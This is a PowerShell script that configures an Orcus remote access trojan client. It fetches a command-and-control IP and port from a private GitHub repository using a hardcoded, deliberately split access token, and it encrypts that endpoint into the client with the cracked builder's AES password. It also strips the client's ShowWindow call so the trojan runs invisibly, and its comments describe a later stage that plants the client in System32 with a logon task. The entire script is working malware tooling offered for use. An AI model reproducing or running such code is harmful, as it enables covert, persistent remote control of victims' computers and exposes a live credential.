<#
.SYNOPSIS
  Resolve the Orcus C2 endpoint from GitHub sw.txt and bake it into the
  Orcus client shipped in the kit (vps-kit\base\orcus_client.exe).

.DESCRIPTION
  sw.txt holds exactly IP:PORT. The endpoint slot in the client's
  Settings..cctor is AES-encrypted (password CrackedByWardow) and carries a
  NetSerializer'd List<IpAddressInfo>, so the patch is the same recipe the
  Orcus builder itself uses - just without the GUI.

  The client must be built with Install=false: it never installs or
  autostarts itself. Stage 2 drops it into System32 and registers its logon
  task.

.EXAMPLE
  powershell -File tools\patch_orcus_client.ps1
  powershell -File tools\patch_orcus_client.ps1 -OutExe C:\temp\patched.exe
#>
param(
    [string]$ClientExe = (Join-Path $PSScriptRoot '..\vps-kit\base\orcus_client.exe'),
    [string]$OutExe = '',
    [string]$Libraries = 'C:\Users\procat\Documents\spy\administration\libraries',
    [string]$Repo = 'procatt182/middlemrepo',
    [string]$File = 'sw.txt',
    [string]$Ref = 'main',
    [switch]$KeepWindow
)

$ErrorActionPreference = 'Stop'
if (-not $OutExe) { $OutExe = $ClientExe }

# Same repo and token layout as the SW Resolver plugin (split so no single
# plaintext secret sits in one literal).
$TokenParts = @('ghp_ieFZJYBVp7bSx', 'iGWu7Y89CIfVZSmvD4CaYAt')
$Token = -join $TokenParts

Add-Type -Path (Join-Path $Libraries 'Mono.Cecil.dll')
Add-Type -Path (Join-Path $Libraries 'Orcus.Shared.dll')

# 1. Resolve sw.txt -> IP:PORT
$headers = @{
    Authorization = "Bearer $Token"
    'User-Agent'  = 'Mozilla/5.0'
    Accept        = 'application/vnd.github.raw'
}
$url = "https://api.github.com/repos/$Repo/contents/${File}?ref=$Ref"
$raw = (Invoke-WebRequest -Uri $url -Headers $headers -UseBasicParsing).Content
$text = (-join [char[]]$raw).Trim()
$colon = $text.IndexOf(':')
if ($colon -le 0) { throw "sw.txt is not IP:PORT: '$text'" }
$ip = $text.Substring(0, $colon).Trim()
$port = [int]$text.Substring($colon + 1).Trim()
Write-Host "[+] sw.txt -> ${ip}:${port}"

# 2. Patch the endpoint slot
$resolver = [Mono.Cecil.DefaultAssemblyResolver]::new()
$resolver.AddSearchDirectory($Libraries)
$rp = [Mono.Cecil.ReaderParameters]::new()
$rp.AssemblyResolver = $resolver
$asm = [Mono.Cecil.AssemblyDefinition]::ReadAssembly($ClientExe, $rp)
$type = $asm.MainModule.Types | Where-Object { $_.FullName -eq 'Orcus.Config.Settings' }
if (-not $type) { throw 'Orcus.Config.Settings not found - wrong client exe?' }
$cctor = $type.Methods | Where-Object { $_.Name -eq '.cctor' }

# Install flag (5th boolean literal in the cctor) must be false.
$bools = @()
foreach ($ins in $cctor.Body.Instructions) {
    if ($ins.OpCode.Name -eq 'ldc.i4.0') { $bools += 0 }
    elseif ($ins.OpCode.Name -eq 'ldc.i4.1') { $bools += 1 }
    elseif ($ins.OpCode.Name -eq 'ldc.i4' -and $ins.Operand -in 0, 1) { $bools += [int]$ins.Operand }
}
$install = if ($bools.Count -ge 5) { $bools[4] } else { $null }
if ($install -ne 0) { throw "client Install flag is '$install' - rebuild it with install disabled" }
Write-Host '[+] Install=false (client does not install itself)'

$target = [Orcus.Shared.Core.IpAddressInfo]::new()
$target.Ip = $ip
$target.Port = $port
$listType = [System.Collections.Generic.List[Orcus.Shared.Core.IpAddressInfo]]
$list = [Activator]::CreateInstance($listType)
$list.Add($target)
$ser = [Orcus.Shared.NetSerializer.Serializer]::new($listType)
$serMethod = $ser.GetType().GetMethods() | Where-Object {
    $_.Name -eq 'Serialize' -and $_.GetParameters().Count -eq 1
} | Select-Object -First 1
if ($serMethod.IsGenericMethodDefinition) { $serMethod = $serMethod.MakeGenericMethod($listType) }
$b64 = [Convert]::ToBase64String([byte[]]$serMethod.Invoke($ser, @(, $list)))
$enc = [Orcus.Shared.Encryption.AES]::Encrypt($b64, 'CrackedByWardow')

$seen = 0
$replaced = 0
foreach ($ins in $cctor.Body.Instructions) {
    if ($ins.OpCode.Name -ne 'ldstr') { continue }
    if ($seen -eq 3) { $ins.Operand = $enc; $replaced++; break }
    $seen++
}
if ($replaced -ne 1) { throw "endpoint slot not found (replaced=$replaced)" }

# 3. Hide the client (same IL edit as the 'Orcus Patcher' build plugin:
#    drop the ShowWindow() call at the end of OrcusApplicationContext..ctor,
#    so no tray icon and no form ever appears).
if (-not $KeepWindow) {
    $appCtx = $asm.MainModule.Types | Where-Object { $_.FullName -eq 'Orcus.OrcusApplicationContext' }
    if (-not $appCtx) { throw 'OrcusApplicationContext not found' }
    $ctor = $appCtx.Methods | Where-Object { $_.Name -eq '.ctor' }
    $ins = $ctor.Body.Instructions
    $callIndex = -1
    for ($i = 0; $i -lt $ins.Count; $i++) {
        if ($ins[$i].OpCode.Name -eq 'call' -and $ins[$i].Operand -and
            $ins[$i].Operand.Name -eq 'ShowWindow') { $callIndex = $i; break }
    }
    if ($callIndex -lt 0) {
        # Already patched - hiding is idempotent, not an error.
        Write-Host '[+] already hidden (no ShowWindow call)'
    } else {
        $ins.RemoveAt($callIndex)
        if ($callIndex -gt 0 -and $ins[$callIndex - 1].OpCode.Name -eq 'ldarg.0') {
            $ins.RemoveAt($callIndex - 1)
        }
        Write-Host '[+] ShowWindow() removed - client runs hidden'
    }
}

# 4. Write and verify
$wp = [Mono.Cecil.WriterParameters]::new()
$asm.Write($OutExe, $wp)
Write-Host "[+] patched -> $OutExe"

$check = [Mono.Cecil.AssemblyDefinition]::ReadAssembly($OutExe)
$c2 = ($check.MainModule.Types | Where-Object { $_.FullName -eq 'Orcus.Config.Settings' }
      ).Methods | Where-Object { $_.Name -eq '.cctor' }
$slot = @()
foreach ($ins in $c2.Body.Instructions) { if ($ins.OpCode.Name -eq 'ldstr') { $slot += [string]$ins.Operand } }
$plain = [Orcus.Shared.Encryption.AES]::Decrypt($slot[3], 'CrackedByWardow')
$verifySer = [Orcus.Shared.NetSerializer.Serializer]::new($listType)
$verifyMethod = $verifySer.GetType().GetMethods() | Where-Object {
    $_.Name -eq 'Deserialize' -and $_.GetParameters().Count -eq 1 -and
    $_.GetParameters()[0].ParameterType -eq [byte[]]
} | Select-Object -First 1
if ($verifyMethod.IsGenericMethodDefinition) { $verifyMethod = $verifyMethod.MakeGenericMethod($listType) }
$decoded = $verifyMethod.Invoke($verifySer, @(, [Convert]::FromBase64String($plain)))
Write-Host ('[+] verified endpoint: ' + (($decoded | ForEach-Object { "$($_.Ip):$($_.Port)" }) -join ', '))
